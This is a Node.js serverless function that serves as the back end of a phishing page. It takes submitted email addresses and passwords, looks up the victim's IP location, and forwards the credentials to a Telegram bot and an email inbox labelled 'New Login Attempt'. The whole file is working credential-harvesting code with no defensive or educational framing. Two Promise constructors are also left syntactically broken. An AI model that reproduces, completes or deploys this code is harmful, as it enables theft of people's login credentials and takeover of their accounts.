const http = require('http');
const https = require('https');
const nodemailer = require('nodemailer');

// --- TELEGRAM BOT CONFIGURATION
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// --- EMAIL CONFIGURATION
const SMTP_HOST = process.env.SMTP_HOST;
const SMTP_PORT = parseInt(process.env.SMTP_PORT);
const SMTP_USER = process.env.SMTP_USER;
const SMTP_PASS = process.env.SMTP_PASS;
const RECIPIENT_EMAIL = process.env.RECIPIENT_EMAIL;

// --- Utility: Retry with Exponential Backoff
async function retryWithBackoff(fn, maxRetries = 3, delayMs = 1000) {
  let lastError;
  for (let i = 0; i < maxRetries; i++) {
    try {
      return await fn();
    } catch (error) {
      lastError = error;
      await new Promise(resolve => setTimeout(resolve, delayMs * (i + 1)));
    }
  }
  throw lastError;
}

// --- Function to get public IP
function getPublicIP() {
  return new Promise((resolve, reject) => {
    const req = http.get('http://api.ipify.org?format=json', (res) => {
      let body = '';
      res.on('data', (chunk) => { body += chunk; });
      res.on('end', () => {
        try {
          const data = JSON.parse(body);
          resolve(data.ip);
        } catch (error) { reject(error); }
      });
    });
    req.on('error', reject);
    req.setTimeout(5000, () => { req.destroy(); reject(new Error('IP fetch timeout')); });
  };
}

// --- Function to get accurate geolocation
async function getIPGeolocation(ip) {
  const fetchGeoForIP = (targetIp) => {
    return new Promise((resolve, reject) => {
      const url = `http://ip-api.com/json/${targetIp}?fields=status,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,query`;
      const req = http.get(url, (res) => {
        let body = '';
        res.on('data', (chunk) => { body += chunk; });
        res.on('end', () => {
          try { resolve(JSON.parse(body)); }
          catch (error) { reject(error); }
        });
      });
      req.on('error', reject);
      req.setTimeout(5000, () => { req.destroy(); reject(new Error('Geo fetch timeout')); });
    };
  };

  if (ip === '127.0.0.1' || ip === '::1' || ip === '::ffff:127.0.0.1') {
    try {
      const publicIp = await getPublicIP();
      return await retryWithBackoff(() => fetchGeoForIP(publicIp));
    } catch (e) {
      console.error('Public IP/Geo failed:', e);
      return { status: 'fail', query: ip };
    }
  }
  try {
    return await retryWithBackoff(() => fetchGeoForIP(ip));
  } catch (e) {
    console.error('Geo fetch failed:', e);
    return { status: 'fail', query: ip };
  }
}

// --- Function to get client IP from request
function getClientIP(event) {
  const xForwardedFor = event.headers['x-forwarded-for'];
  if (xForwardedFor) {
    return xForwardedFor.split(',')[0].trim();
  }
  return event.headers['client-ip'] || '127.0.0.1';
}

// --- Function to send message to Telegram
function sendToTelegram(message) {
  return new Promise((resolve, reject) => {
    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
      console.log('Telegram: Missing credentials');
      resolve(false);
      return;
    }

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const postData = JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message });
    const options = {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(postData, 'utf8')
      }
    };
    const req = https.request(url, options, (res) => {
      let body = '';
      res.on('data', chunk => body += chunk);
      res.on('end', () => {
        try {
          const jsonResponse = JSON.parse(body);
          if (jsonResponse.ok) {
            console.log('✅ Telegram message sent');
            resolve(true);
          } else {
            console.error('❌ Telegram error:', jsonResponse);
            reject(new Error('Telegram API error'));
          }
        } catch (e) {
          console.error('❌ Telegram parse error:', e);
          reject(e);
        }
      });
    });
    req.on('error', (error) => {
      console.error('❌ Telegram request error:', error);
      reject(error);
    });
    req.setTimeout(30000, () => {
      req.destroy();
      reject(new Error('Telegram timeout'));
    });
    req.write(postData);
    req.end();
  });
}

// --- Function to send email
function sendEmail(message) {
  return new Promise((resolve, reject) => {
    if (!SMTP_HOST || !SMTP_PORT || !SMTP_USER || !SMTP_PASS || !RECIPIENT_EMAIL) {
      console.log('Email: Missing credentials');
      resolve(false);
      return;
    }

    const transporter = nodemailer.createTransport({
      host: SMTP_HOST,
      port: SMTP_PORT,
      secure: SMTP_PORT === 465,
      auth: {
        user: SMTP_USER,
        pass: SMTP_PASS
      },
      tls: { rejectUnauthorized: false }
    });

    const mailOptions = {
      from: SMTP_USER,
      to: RECIPIENT_EMAIL,
      subject: 'New Login Attempt',
      text: message
    };

    transporter.sendMail(mailOptions, (error, info) => {
      if (error) {
        console.error('❌ Email error:', error);
        reject(error);
      } else {
        console.log('✅ Email sent:', info.messageId);
        resolve(true);
      }
    });
  });
}

exports.handler = async function(event, context) {
  // Only allow POST requests
  if (event.httpMethod !== 'POST') {
    return {
      statusCode: 405,
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ error: 'Method Not Allowed' })
    };
  }

  try {
    const data = JSON.parse(event.body);
    const clientIP = getClientIP(event);
    
    const geoData = await getIPGeolocation(clientIP);

    let message = '';
    if (data.email) message += `Email: ${data.email}\n`;
    if (data.password) message += `Password: ${data.password}\n`;
    if (data.staySignedIn !== undefined) {
      message += `Stay Signed In: ${data.staySignedIn ? 'Yes' : 'No'}\n`;
    }

    message += `\nLocation Info:\n`;
    message += `IP: ${geoData.query || clientIP}\n`;
    message += `Country: ${geoData.country || 'N/A'} (${geoData.countryCode || 'N/A'})\n`;
    message += `State/Region: ${geoData.regionName || 'N/A'} (${geoData.region || 'N/A'})\n`;
    message += `City: ${geoData.city || 'N/A'}\n`;
    message += `ZIP/Postal Code: ${geoData.zip || 'N/A'}\n`;
    message += `Coordinates: ${geoData.lat || 'N/A'}, ${geoData.lon || 'N/A'}\n`;
    message += `Timezone: ${geoData.timezone || 'N/A'}\n`;
    message += `Network/ISP: ${geoData.isp || 'N/A'}\n`;
    message += `Organization: ${geoData.org || 'N/A'}\n`;
    message += `AS: ${geoData.as || 'N/A'}\n`;
    
    message += `\nPlatform: ${data.platformDetails || 'N/A'}\n`;
    message += `Time: ${new Date().toLocaleString()}`;

    console.log('📨 Message prepared, sending...');

    // Send Telegram and Email IN PARALLEL
    const [telegramResult, emailResult] = await Promise.allSettled([
      sendToTelegram(message),
      sendEmail(message)
    ]);

    const finalTelegramResult = telegramResult.status === 'fulfilled' ? telegramResult.value : false;
    const finalEmailResult = emailResult.status === 'fulfilled' ? emailResult.value : false;

    return {
      statusCode: 200,
      headers: {
        'Content-Type': 'application/json',
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type'
      },
      body: JSON.stringify({
        success: true,
        telegramSent: finalTelegramResult,
        emailSent: finalEmailResult
      })
    };
  } catch (error) {
    console.error('❌ Request error:', error);
    return {
      statusCode: 500,
      headers: {
        'Content-Type': 'application/json',
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type'
      },
      body: JSON.stringify({ success: false, error: error.message })
    };
  }
};
